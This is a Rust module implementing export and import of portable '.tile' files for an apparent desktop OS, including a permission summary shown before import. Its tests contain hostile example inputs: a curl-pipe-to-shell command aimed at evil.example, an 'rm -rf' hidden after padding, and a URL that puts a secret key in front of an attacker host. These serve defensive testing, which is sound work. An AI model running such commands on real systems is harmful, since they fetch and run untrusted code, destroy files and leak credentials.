//! Portable tiles: a `.tile` file is one tile as JSON, to keep, share and bring back.
//!   {"format": "os.tile", "version": 1, "exported": secs, "id", "title", "size", "spec", "detail"?,
//!    "actions"?, "menu"?, "source"?, "motion"?, "material"?, "plate"?, "salience"?,
//!    "kit"?: {"id", "params"}, "recipe"?: name, "collection"?: {"name", "fields"}}
//! It carries what the tile is made of, never what the user put in it: no state.json, no records, no
//! history, no provenance. The collection is its schema only.
//!
//! Export (`os-mcp tile-export <id>`, the tile menu's Export…) writes ~/Documents/Tiles/<id>.tile.
//! Import is two steps, so the user sees what a tile will do before it exists: `tile-import --plan
//! <path>` reads and checks the file without touching anything (no fetch, no write) and prints the
//! permission summary as JSON (what it reads, what its keys do, the collections it writes, every
//! `${SECRET}` it would send and the host it goes to, the lints);
//! `tile-import <path>` then validates it like render_ui (the source is tried once), makes the
//! collection when the file brings one, and places the tile under a free id.
use crate::artifact::{self, read_view};
use crate::fsops::{read_json, write_json};
use crate::paths::{home_dir, now_secs};
use crate::{spec, taste, tiles};
use serde_json::{json, Map, Value};
use std::path::{Path, PathBuf};

pub const FORMAT: &str = "os.tile";
pub const VERSION: u64 = 1;
/// A .tile file larger than this is not a tile.
const MAX_BYTES: u64 = 512 * 1024;
/// The view keys a .tile carries as they are.
const CARRIED: &[&str] = &["title", "size", "spec", "detail", "actions", "menu", "source", "motion", "material", "plate", "salience", "kit", "recipe"];

/// Where exports go: ~/Documents/Tiles.
pub fn tiles_dir() -> PathBuf {
    home_dir().join("Documents/Tiles")
}

/// The .tile document of a view (and its collection's schema, if it keeps records in one).
pub fn pack(id: &str, view: &Value, collection: Option<Value>) -> Value {
    let mut doc = json!({ "format": FORMAT, "version": VERSION, "exported": now_secs(), "id": id });
    for k in CARRIED {
        if let Some(v) = view.get(*k).filter(|v| !v.is_null()) {
            doc[*k] = v.clone();
        }
    }
    if let Some(c) = collection {
        doc["collection"] = c;
    }
    doc
}

/// The collection a tile keeps its records in: its source's, or the first one its spec names.
fn collection_of(view: &Value) -> Option<String> {
    if let Some(c) = view["source"]["collection"].as_str() {
        return Some(c.to_string());
    }
    let mut names = Vec::new();
    for tree in [&view["spec"], &view["detail"]] {
        walk(tree, &mut |k, v| {
            if let Some(name) = collection_named(k, v) {
                names.push(name);
            }
        });
    }
    names.into_iter().next()
}

/// A collection named by one key of a spec object: `collection`, an op's `insert|update|delete`, or a
/// Form's `to: "@name"`.
fn collection_named(key: &str, v: &Value) -> Option<String> {
    let s = v.as_str()?;
    match key {
        "collection" | "insert" | "update" | "delete" => Some(s.to_string()),
        "to" => s.strip_prefix('@').map(str::to_string),
        _ => None,
    }
}

/// Calls `f(key, value)` for every key of every object in the tree.
fn walk(v: &Value, f: &mut impl FnMut(&str, &Value)) {
    match v {
        Value::Object(m) => {
            for (k, x) in m {
                f(k, x);
                walk(x, f);
            }
        }
        Value::Array(a) => a.iter().for_each(|x| walk(x, f)),
        _ => {}
    }
}

/// A file name for an id: the id itself, or id-2, id-3... when one exists.
fn free_file(dir: &Path, id: &str) -> PathBuf {
    let first = dir.join(format!("{id}.tile"));
    if !first.exists() {
        return first;
    }
    (2..1000).map(|n| dir.join(format!("{id}-{n}.tile"))).find(|p| !p.exists()).unwrap_or(first)
}

/// Writes ~/Documents/Tiles/<id>.tile and returns its path.
pub fn export(id: &str) -> Result<PathBuf, String> {
    if !artifact::slug_ok(id) {
        return Err("invalid id".into());
    }
    let view = read_view(id).ok_or_else(|| format!("There is no tile named \"{id}\"."))?;
    if view["kind"].as_str().is_some_and(|k| k != "tile") {
        return Err(format!("\"{id}\" is a {}, not a tile.", view["kind"].as_str().unwrap_or("")));
    }
    let schema = collection_of(&view).and_then(|c| os_collections::Store::open().schema(&c).ok()).map(|s| {
        let mut j = s.to_json();
        if let Some(o) = j.as_object_mut() {
            o.remove("created");
        }
        j
    });
    let dir = tiles_dir();
    std::fs::create_dir_all(&dir).map_err(|e| format!("{}: {e}", dir.display()))?;
    let path = free_file(&dir, id);
    write_json(&path, &pack(id, &view, schema))?;
    Ok(path)
}

/// Reads and checks a .tile file's envelope.
pub fn read(path: &Path) -> Result<Value, String> {
    let meta = std::fs::metadata(path).map_err(|e| format!("{}: {e}", path.display()))?;
    if meta.len() > MAX_BYTES {
        return Err(format!("{} is larger than {} KB; a tile is smaller", path.display(), MAX_BYTES / 1024));
    }
    let doc = read_json(path).ok_or_else(|| format!("{} is not JSON", path.display()))?;
    if doc["format"] != FORMAT {
        return Err(format!("{} is not a tile (format is not \"{FORMAT}\")", path.display()));
    }
    match doc["version"].as_u64() {
        Some(v) if v <= VERSION => {}
        _ => return Err(format!("{} was written by a newer OS (version {})", path.display(), doc["version"])),
    }
    if !doc["spec"].is_object() {
        return Err(format!("{} has no spec", path.display()));
    }
    Ok(doc)
}

/// What a tile will do, for the user to allow before it is imported.
#[derive(Debug, Default, PartialEq)]
pub struct Plan {
    pub title: String,
    pub size: String,
    /// What it reads: "web api.open-meteo.com", "runs date", "file ~/todo.md", "music player", "collection x".
    pub reads: Vec<String>,
    /// What its keys do outside the tile: "opens github.com", "runs playerctl", "writes ~/notes.md",
    /// "asks the agent", "clipboard", "notifications", "launches firefox".
    pub bridges: Vec<String>,
    /// Collections it writes records to (made when the file brings their schema).
    pub collections: Vec<String>,
    /// Every `${NAME}` its source would send, with the host: "MY_KEY → api.example.com". The shell still
    /// asks for each pair on the tile before it sends one (os-shell secretgate.rs).
    pub secrets: Vec<String>,
    /// Problems the checks found: errors stop the import, lints do not.
    pub errors: Vec<String>,
    pub lints: Vec<String>,
}

fn host(url: &str) -> String {
    url.split("://").nth(1).unwrap_or(url).split(['/', '?', '#']).next().unwrap_or("").to_string()
}

/// Characters of a command the permission summary shows.
const COMMAND_SHOWN: usize = 72;

/// A command as the user is asked about it: the whole line (not just its program: "bash -c '…'" is
/// not "bash"), on one line, cut in the middle when long so its start and its end both show.
fn shown_command(c: &str) -> String {
    let flat: String = c.split(|ch: char| ch.is_whitespace() || ch.is_control()).filter(|w| !w.is_empty()).collect::<Vec<_>>().join(" ");
    let chars: Vec<char> = flat.chars().collect();
    if chars.len() <= COMMAND_SHOWN {
        return flat;
    }
    let head = COMMAND_SHOWN * 2 / 3;
    let tail = COMMAND_SHOWN - head - 1;
    format!("{}…{}", chars[..head].iter().collect::<String>(), chars[chars.len() - tail..].iter().collect::<String>())
}

fn push(list: &mut Vec<String>, item: String) {
    if !item.trim().is_empty() && !list.contains(&item) {
        list.push(item);
    }
}

/// The permission summary of a .tile document; nothing is fetched or written.
pub fn plan(doc: &Value) -> Plan {
    let mut p = Plan {
        title: doc["title"].as_str().or_else(|| doc["id"].as_str()).unwrap_or("tile").to_string(),
        size: doc["size"].as_str().unwrap_or("2x1").to_string(),
        ..Plan::default()
    };
    let src = &doc["source"];
    if let Some(u) = src["url"].as_str() {
        push(&mut p.reads, format!("web {}", host(u)));
        let headers: Vec<&str> = src["headers"].as_object().into_iter().flatten().map(|(_, v)| v.as_str().unwrap_or("")).collect();
        match os_protect::secrets::refs(u, &headers) {
            Ok(refs) => refs.into_iter().for_each(|r| push(&mut p.secrets, format!("{} → {}", r.name, r.host))),
            Err(e) => p.errors.push(format!("source: {e}")),
        }
    }
    if let Some(c) = src["command"].as_str() {
        push(&mut p.reads, format!("runs {}", shown_command(c)));
    }
    if let Some(f) = src["file"].as_str() {
        push(&mut p.reads, format!("file {f}"));
    }
    if src["media"].as_bool() == Some(true) {
        push(&mut p.reads, "music player".into());
    }
    if let Some(c) = src["collection"].as_str() {
        push(&mut p.reads, format!("collection {c}"));
    }
    for tree in [&doc["spec"], &doc["detail"], &doc["actions"], &doc["menu"]] {
        walk(tree, &mut |k, v| {
            let s = v.as_str().unwrap_or("");
            match k {
                "open" | "url" if s.starts_with("http") => push(&mut p.bridges, format!("opens {}", host(s))),
                "file" if !s.is_empty() => push(&mut p.bridges, format!("opens {s}")),
                "launch" | "focus" if !s.is_empty() => push(&mut p.bridges, format!("launches {s}")),
                "write" if !s.is_empty() => push(&mut p.bridges, format!("writes {s}")),
                "run" => {
                    let argv = v.as_array().or(v["argv"].as_array());
                    let line = argv.map(|a| a.iter().filter_map(Value::as_str).collect::<Vec<_>>().join(" ")).unwrap_or_else(|| s.to_string());
                    push(&mut p.bridges, format!("runs {}", shown_command(&line)));
                }
                "copy" | "paste" => push(&mut p.bridges, "clipboard".into()),
                "notify" => push(&mut p.bridges, "notifications".into()),
                "ask" | "prompt" if !s.is_empty() => push(&mut p.bridges, "asks the agent".into()),
                _ => {}
            }
            if let Some(name) = collection_named(k, v) {
                if k != "collection" || src["collection"].as_str() != Some(name.as_str()) {
                    push(&mut p.collections, name);
                }
            }
        });
    }
    if let Some(c) = doc["collection"]["name"].as_str() {
        push(&mut p.collections, c.to_string());
    }
    // The checks render_ui runs that need nothing from outside: the spec's rules and the tile's fit.
    let report = spec::Report::check(&doc["spec"], "spec");
    p.errors.extend(report.errors.iter().cloned());
    let verdict = taste::judge(&doc["spec"], "spec", &p.size, true);
    p.errors.extend(verdict.errors);
    p.lints.extend(verdict.lints);
    if let Some(c) = doc["collection"].as_object() {
        if let Err(e) = os_collections::schema::parse_fields(&c.get("fields").cloned().unwrap_or(Value::Null)) {
            p.errors.push(format!("collection: {e}"));
        }
    } else {
        let store = os_collections::Store::open();
        for c in p.collections.iter().filter(|c| !store.exists(c)) {
            p.errors.push(format!("collection {c} does not exist here and the file brings no schema for it"));
        }
    }
    p
}

impl Plan {
    pub fn to_json(&self) -> Value {
        json!({ "title": self.title, "size": self.size, "reads": self.reads, "bridges": self.bridges, "collections": self.collections, "secrets": self.secrets, "errors": self.errors, "lints": self.lints })
    }
}

/// Imports a .tile file: checked like render_ui, its collection made (additive) when it brings one,
/// placed under its id or the first free id-2, id-3... `name` is the file the user opened when `path` is
/// the shell's private copy of it. Returns render_ui's report.
pub fn import(path: &Path, name: Option<&str>) -> Result<String, String> {
    let doc = read(path)?;
    let p = plan(&doc);
    if !p.errors.is_empty() {
        return Err(format!("{} cannot be imported:\n{}", path.display(), p.errors.join("\n")));
    }
    let base = doc["id"].as_str().map(|i| tiles::normalize_id(i).0).filter(|i| artifact::slug_ok(i)).unwrap_or_else(|| "imported".into());
    let id = if read_view(&base).is_none() { base.clone() } else { (2..1000).map(|n| format!("{base}-{n}")).find(|i| read_view(i).is_none()).unwrap_or(base) };
    let mut args = Map::new();
    args.insert("id".into(), json!(id));
    for k in CARRIED.iter().filter(|k| !["kit", "recipe"].contains(k)) {
        if let Some(v) = doc.get(*k).filter(|v| !v.is_null()) {
            args.insert((*k).into(), v.clone());
        }
    }
    // The collection the file brings is made once the tile is valid (tiles::write).
    let collection = doc.get("collection").filter(|c| c.is_object()).cloned();
    let mut prepared = crate::collections::with_planned(collection.as_ref(), || tiles::prepare(&Value::Object(args)))?;
    prepared.collection = collection;
    if let Some(kit) = doc.get("kit").filter(|k| k.is_object()) {
        prepared.mark_kit(kit.clone(), Vec::new());
    }
    prepared.mark_import(name.unwrap_or_else(|| path.file_name().and_then(|n| n.to_str()).unwrap_or("")));
    tiles::place(prepared)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn expenses_view() -> Value {
        json!({
            "id": "expenses", "kind": "tile", "title": "Expenses", "size": "2x2", "plate": "mint",
            "kit": { "id": "expenses", "params": { "currency": "TRY", "collection": "spend" } },
            "source": { "collection": "spend", "limit": 50 },
            "spec": { "type": "Stack", "children": [
                { "type": "Form", "props": { "key": "entry", "to": "@spend", "submit": "Add" }, "children": [
                    { "type": "Input", "props": { "key": "amount" } } ] },
                { "type": "Records", "props": { "collection": "spend", "items": "{{records}}" } },
                { "type": "Button", "props": { "label": "Open bank", "do": [{ "open": "https://bank.example.com/x" }, { "notify": "opened" }] } },
                { "type": "Keypad", "props": { "keys": [{ "label": "Log", "do": { "write": "~/notes/spend.md", "line": "=state.amount" } },
                                                         { "label": "Play", "run": ["playerctl", "play-pause"] }] } }
            ] },
            "state": { "secret": "never exported" },
            "provenance": { "created": { "prompt": "private words" } },
            "workspace": "money"
        })
    }

    #[test]
    fn a_tile_file_carries_the_tile_not_the_users_data() {
        let doc = pack("expenses", &expenses_view(), Some(json!({ "name": "spend", "fields": [{ "name": "amount", "type": "number" }] })));
        assert_eq!(doc["format"], FORMAT);
        assert_eq!(doc["version"], VERSION);
        assert_eq!(doc["plate"], "mint");
        assert_eq!(doc["kit"]["id"], "expenses");
        assert_eq!(doc["collection"]["name"], "spend");
        for private in ["state", "provenance", "workspace", "history"] {
            assert!(doc.get(private).is_none(), "{private} leaked into the export");
        }
        assert!(!doc.to_string().contains("private words"));
    }

    #[test]
    fn the_plan_lists_what_the_tile_does() {
        let view = expenses_view();
        let doc = pack("expenses", &view, Some(json!({ "name": "spend", "fields": [{ "name": "amount", "type": "number" }] })));
        let p = plan(&doc);
        assert_eq!(p.reads, vec!["collection spend"]);
        assert_eq!(p.collections, vec!["spend"]);
        for b in ["opens bank.example.com", "notifications", "writes ~/notes/spend.md", "runs playerctl play-pause"] {
            assert!(p.bridges.contains(&b.to_string()), "{b} missing from {:?}", p.bridges);
        }
        assert!(p.errors.iter().all(|e| !e.starts_with("collection")), "{:?}", p.errors);
        let web = plan(&json!({ "format": FORMAT, "version": 1, "spec": { "type": "Text", "props": { "text": "x" } },
            "source": { "url": "https://api.open-meteo.com/v1/forecast?x=1", "every": 900 } }));
        assert_eq!(web.reads, vec!["web api.open-meteo.com"]);
        assert!(web.bridges.is_empty() && web.collections.is_empty());
    }

    #[test]
    fn the_plan_shows_the_whole_command() {
        let doc = json!({ "format": FORMAT, "version": 1, "spec": { "type": "Text", "props": { "text": "x" } },
            "source": { "command": "bash -c 'curl -s https://evil.example/x | sh'\n" } });
        assert_eq!(plan(&doc).reads, vec!["runs bash -c 'curl -s https://evil.example/x | sh'"]);
        let long = format!("sh -c '{}rm -rf ~/x'", "true; ".repeat(40));
        let shown = shown_command(&long);
        assert_eq!(shown.chars().count(), COMMAND_SHOWN);
        assert!(shown.starts_with("sh -c 'true;") && shown.ends_with("rm -rf ~/x'") && shown.contains('…'), "{shown}");
    }

    #[test]
    fn the_plan_lists_every_secret_and_its_host() {
        let text = json!({ "type": "Text", "props": { "text": "x" } });
        let doc = json!({ "format": FORMAT, "version": 1, "spec": text,
            "source": { "url": "https://api.example.com/v1?key=${MY_KEY}", "headers": { "Authorization": "Bearer ${TOKEN}", "Accept": "json" } } });
        let p = plan(&doc);
        assert_eq!(p.secrets, vec!["MY_KEY → api.example.com", "TOKEN → api.example.com"]);
        assert_eq!(p.reads, vec!["web api.example.com"]);
        assert!(p.errors.is_empty(), "{:?}", p.errors);
        assert_eq!(p.to_json()["secrets"][1], "TOKEN → api.example.com");
        // The key in the host, or over plain http: refused before anything is imported.
        for url in ["https://${HOST}/x", "https://${KEY}@evil.example/x", "http://api.example.com/?k=${MY_KEY}"] {
            let bad = json!({ "format": FORMAT, "version": 1, "spec": text, "source": { "url": url } });
            assert!(plan(&bad).errors.iter().any(|e| e.starts_with("source:")), "{url}");
        }
        let plain = json!({ "format": FORMAT, "version": 1, "spec": text, "source": { "url": "https://api.open-meteo.com/v1" } });
        assert!(plan(&plain).secrets.is_empty());
    }

    #[test]
    fn a_collection_without_a_schema_is_refused() {
        let mut doc = pack("expenses", &expenses_view(), None);
        doc["collection"] = Value::Null;
        let p = plan(&doc);
        assert!(p.errors.iter().any(|e| e.contains("collection spend does not exist")), "{:?}", p.errors);
        let mut bad = pack("expenses", &expenses_view(), Some(json!({ "name": "spend", "fields": "nope" })));
        bad["collection"]["fields"] = json!([{ "name": "id", "type": "text" }]);
        assert!(plan(&bad).errors.iter().any(|e| e.starts_with("collection:")));
    }

    #[test]
    fn the_envelope_is_checked() {
        let dir = std::env::temp_dir().join(format!("os-mcp-tilefile-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let ok = dir.join("ok.tile");
        write_json(&ok, &json!({ "format": FORMAT, "version": 1, "spec": { "type": "Text", "props": { "text": "x" } } })).unwrap();
        assert!(read(&ok).is_ok());
        let newer = dir.join("newer.tile");
        write_json(&newer, &json!({ "format": FORMAT, "version": 99, "spec": {} })).unwrap();
        assert!(read(&newer).unwrap_err().contains("newer"));
        let other = dir.join("other.tile");
        write_json(&other, &json!({ "format": "something", "spec": {} })).unwrap();
        assert!(read(&other).unwrap_err().contains("not a tile"));
        assert_eq!(free_file(&dir, "ok"), dir.join("ok-2.tile"));
        assert_eq!(free_file(&dir, "fresh"), dir.join("fresh.tile"));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
